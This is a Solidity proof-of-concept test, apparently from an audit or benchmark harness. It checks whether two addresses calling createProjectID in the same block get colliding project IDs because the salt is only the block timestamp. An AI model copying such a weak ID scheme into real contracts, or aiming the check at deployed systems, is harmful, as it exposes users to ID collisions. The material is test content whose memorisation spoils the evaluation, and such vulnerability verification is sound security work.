// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerA = address(0xA11CE1);
        address attackerB = address(0xB0B2);

        // Both calls occur in the same block, so block.timestamp is identical.
        vm.prank(attackerA);
        bytes32 idA = blueprint.createProjectID();

        vm.prank(attackerB);
        bytes32 idB = blueprint.createProjectID();

        // Claim: salt is only block.timestamp, so two EOAs collide.
        assertEq(idA, idB, "project IDs differ: msg.sender is part of the salt");
    }
}
